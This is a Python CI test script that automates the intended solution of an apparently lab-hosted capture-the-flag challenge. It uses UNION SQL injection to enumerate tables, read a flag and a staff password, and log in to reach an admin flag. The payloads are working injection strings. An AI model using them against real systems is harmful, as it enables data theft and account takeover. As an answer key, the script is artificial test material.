#!/usr/bin/env python3
"""Player-path E2E: UNION injection on book search -> internal token
-> staff migration credential -> staff login -> admin note code.
Only uses player-reachable HTTP; exact Flags compared with Manifest
values passed via environment by CI (never printed)."""
import http.cookiejar, json, os, re, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("TARGET_URL", "http://127.0.0.1:8080").rstrip("/")
WEB = os.environ["EXPECTED_WEB_FLAG"]
ADMIN = os.environ["EXPECTED_ADMIN_FLAG"]
FLAG_RE = re.compile(r"TTP\{[a-z2-7]{16}\}")

def opener():
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def call(op, path, data=None):
    req = urllib.request.Request(BASE + path,
        data=json.dumps(data).encode() if data is not None else None,
        headers={"Content-Type": "application/json"},
        method="POST" if data is not None else "GET")
    try:
        with op.open(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def search(op, q):
    status, body = call(op, "/api/search?q=" + urllib.parse.quote(q))
    return status, json.loads(body)

op = opener()
print("[1/6] Column count via UNION SELECT NULL,...")
cols = None
for n in range(1, 10):
    status, _ = search(op, "' UNION SELECT " + ",".join(["NULL"] * n) + "--")
    if status == 200:
        cols = n; break
assert cols == 6, cols

print("[2/6] PostgreSQL type strictness: text in integer column fails")
status, body = search(op, "' UNION SELECT 'x',NULL,NULL,NULL,NULL,NULL--")
assert status == 500 and ("cannot be matched" in json.dumps(body)
    or "invalid input syntax for type integer" in json.dumps(body)), (status, body)

print("[3/6] Enumerate tables via information_schema")
status, body = search(op, "' UNION SELECT NULL,table_name,NULL,NULL,NULL,NULL "
                           "FROM information_schema.tables WHERE table_schema='public'--")
tables = {r["title"] for r in body["results"] if r.get("title")}
assert "internal_records" in tables and "staff_migration_accounts" in tables, tables

print("[4/6] Read internal procurement token (Web Flag)")
status, body = search(op, "' UNION SELECT NULL,title,body,NULL,NULL,NULL FROM internal_records--")
found = FLAG_RE.findall(json.dumps(body, ensure_ascii=False))
assert WEB in found, "web flag not retrieved via UNION"

print("[5/6] Read staff migration credential and log in as staff")
status, body = search(op, "' UNION SELECT NULL,username,temp_password,NULL,NULL,NULL "
                           "FROM staff_migration_accounts--")
rows = [r for r in body["results"]
        if str(r.get("author", "")).startswith("tmp-")]
assert rows, body
cred = rows[0]
status, body = call(op, "/api/login", {"username": cred["title"], "password": cred["author"]})
assert status == 200 and json.loads(body)["user"]["role"] == "staff", (status, body)

print("[6/6] Admin note settlement code (Admin Flag)")
status, body = call(op, "/api/admin/overview")
assert status == 200
assert ADMIN in FLAG_RE.findall(body), "admin flag not retrieved"
print("PASS: UNION column/type probing, schema enumeration, both Flags via player path")
